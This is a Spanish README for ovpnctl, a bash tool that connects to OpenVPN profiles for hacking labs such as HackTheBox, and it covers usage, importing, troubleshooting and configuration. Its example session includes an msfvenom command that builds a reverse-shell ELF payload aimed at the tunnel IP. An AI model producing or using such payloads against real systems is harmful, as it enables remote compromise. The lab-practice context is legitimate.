# ovpnctl

Conéctate a tus perfiles `.ovpn` con un menú `fzf`, openvpn en segundo plano y
un solo túnel a la vez. Pensado para labs como HackTheBox, TryHackMe o Hack
Smarter, pero sirve con cualquier `.ovpn`.

```
$ vpn add                      # importa los .ovpn de ~/Downloads a ~/VPNs/<plataforma>/
+ HTB/machines_us-4.ovpn
+ HTB/machines_us-2-tcp.ovpn

$ vpn us-4
Conectando a machines_us-4.ovpn…
Conectado: machines_us-4.ovpn → 10.10.14.7 (IP copiada)

$ msfvenom -p linux/x64/shell_reverse_tcp LHOST=$(vpn ip) LPORT=443 -f elf -o shell

$ vpn status
● Conectado   machines_us-4.ovpn (HTB)
  IP          10.10.14.7
  PID         48213
  Tiempo      00:12:41

$ vpn off
Desconectado (machines_us-4.ovpn)
```

## Por qué

`sudo openvpn archivo.ovpn` te deja una terminal ocupada y no te dice si el
túnel sigue arriba. `vpn` lo lanza en segundo plano, espera a que la interfaz
tenga IP y te dice qué falló si algo sale mal (credenciales, certificado
revocado, UDP bloqueado…). Además corta cualquier VPN anterior, para que nunca
queden dos túneles abiertos.

## Uso

| Comando | Qué hace |
|---|---|
| `vpn` | Menú `fzf` con tus perfiles de `~/VPNs` (con servidor, protocolo y fechas del certificado) y conecta. |
| `vpn <texto>` | Menú prefiltrado por nombre o carpeta. Si hay una sola coincidencia (p. ej. `vpn thm`), conecta directo. |
| `vpn .` | Usa los `.ovpn` de la carpeta actual en vez de la biblioteca. |
| `vpn <archivo>` | Conecta a ese `.ovpn`. |
| `vpn r` | Reconecta el último perfil usado. |
| `vpn off` | Corta la VPN. |
| `vpn status` | Perfil, IP, PID y tiempo conectado. Sale con código 0 si hay un túnel arriba. |
| `vpn ip` | Solo la IP del túnel, para usarla en comandos: `LHOST=$(vpn ip)`. |
| `vpn log [-f]` | Log de openvpn (`-f` para seguirlo). |
| `vpn add [archivos…] [CARPETA]` | Importa perfiles a la biblioteca (ver abajo). Sin archivos, importa los de `~/Downloads`. |
| `vpn deps [-y]` | Revisa las dependencias e instala las que falten. |

### La biblioteca: `~/VPNs`

Tus perfiles viven en `~/VPNs/<PLATAFORMA>/`, por ejemplo `~/VPNs/HTB/`,
`~/VPNs/THM/`. `vpn` solo mira ahí, así que un `.ovpn` cualquiera en la carpeta
donde estés (por ejemplo en el `loot/` de una máquina) nunca se mezcla con los tuyos.

`vpn add` los ordena por ti:

- **Carpeta:** la aprende de tu biblioteca: si ya tienes perfiles de ese servidor en `HSM/`, los nuevos van a `HSM/`. Si no, reconoce `hackthebox` → `HTB` y `tryhackme` → `THM`. Si tampoco, te pide la carpeta: `vpn add perfil.ovpn LAB`.
- **Nombre:** le quita el ` (1)` que agrega el navegador, y si el perfil es TCP le agrega `-tcp` (`machines_us-2(1).ovpn` → `machines_us-2-tcp.ovpn`).
- **Duplicados:** si ya tenías el mismo archivo, borra la copia. Si tenías uno distinto con ese nombre (lo regeneraste en la web), se queda el más nuevo según la fecha de emisión del certificado.
- Mueve los perfiles con permisos `600`. Si renombra el perfil que estabas usando, `vpn r` sigue funcionando.

### Cuando algo falla

- **Certificado vencido o todavía no válido:** no intenta conectar y te dice por qué.
- **`AUTH_FAILED`:** usuario o contraseña rechazados.
- **Certificado rechazado por el servidor:** el perfil fue revocado o regenerado; descarga uno nuevo e impórtalo con `vpn add`.
- **El servidor no responde:** si tienes la variante TCP del mismo servidor, te la sugiere (`vpn machines_us-2-tcp`), por si la red bloquea UDP.
- **Ctrl+C** mientras espera la conexión cancela y no deja openvpn corriendo.

Al conectar, corta el openvpn anterior, incluso uno que hayas lanzado a mano con
`sudo openvpn`. No toca openvpn dentro de contenedores (Docker, Podman, LXC,
k8s) ni servicios de systemd.

## Instalación

```bash
git clone https://github.com/b4rp/ovpnctl.git
cd ovpnctl
./install.sh
```

`install.sh` revisa las dependencias y te ofrece instalar las que falten (con
pacman, apt, dnf, zypper o apk). Después enlaza `vpn` en `~/.local/bin` y crea
`~/VPNs`. Con `-y` instala sin preguntar.

Dependencias: `bash` 5, `openvpn`, `fzf`, `sudo`, `iproute2` (`ip`), `procps`
(`pgrep`), `util-linux` (`flock`). Opcionales: `openssl` (fechas de los
certificados) y `xclip` o `wl-clipboard` (copiar la IP).

Después descarga tus `.ovpn` y ejecuta `vpn add`.

## Integración con polybar (opcional)

Si el perfil está en una carpeta `HTB/` o `THM/`, `vpn` escribe `htb` o `thm` en
`~/.cache/vpn_platform` y manda `USR1` al proceso cuyo PID está en
`$XDG_RUNTIME_DIR/ipinfo-vpn.pid`, solo si ese proceso es un script llamado
`IpInfo`. Así un módulo de polybar puede cambiar el logo y el color al instante.
Si no usas nada de esto, no pasa nada.

## Configuración

Todo se puede cambiar con variables de entorno:

| Variable | Por defecto | Uso |
|---|---|---|
| `VPN_ROOT` | `~/VPNs` | La biblioteca de perfiles. |
| `VPN_DOWNLOADS` | `~/Downloads` | De dónde importa `vpn add` sin argumentos. |
| `VPN_TIMEOUT` | `20` | Segundos de espera al conectar. |
| `VPN_CLIPBOARD` | `1` | `0` para no copiar la IP al portapapeles al conectar. |
| `VPN_SUDO` | `sudo` (vacío si eres root) | Prefijo para los comandos con privilegios. |
| `VPN_OPENVPN` | `openvpn` | Binario de openvpn. |
| `VPN_PM` | autodetectado | Gestor de paquetes para `vpn deps` (`pacman`, `apt-get`, `dnf`, `zypper`, `apk`). |
| `VPN_STATE_DIR` | `$XDG_RUNTIME_DIR/vpn` | PID, log y estado de la conexión actual. |
| `VPN_CACHE_DIR` | `~/.cache/vpn` | Último perfil usado (para `vpn r`). |
| `VPN_PLATFORM_FILE` | `~/.cache/vpn_platform` | Archivo de plataforma para la polybar. |
| `VPN_IPINFO_PIDFILE` | `$XDG_RUNTIME_DIR/ipinfo-vpn.pid` | PID al que avisar con `USR1`. |
| `VPN_CGROUP_SKIP` | `docker\|containerd\|libpod\|lxc\|kubepods\|machine\.slice\|system\.slice` | openvpn en estos cgroups no se cortan. |

## Tests

```bash
bash tests/test_vpn.sh              # todos
bash tests/test_vpn.sh test_off     # uno
```

Usan dobles de `openvpn`, `ip`, `fzf`, `xclip`, `sudo` y los gestores de
paquetes (en `tests/fakebin/`). No necesitan root ni red, y nunca tocan un
openvpn real.

## Seguridad

- No subas tus `.ovpn` a ningún repo: llevan tu llave privada. El `.gitignore` de este repo los bloquea.
- No recomiendo una regla `NOPASSWD` de sudo para `openvpn`: un `.ovpn` puede ejecutar scripts como root.

## Licencia

[MIT](LICENSE)
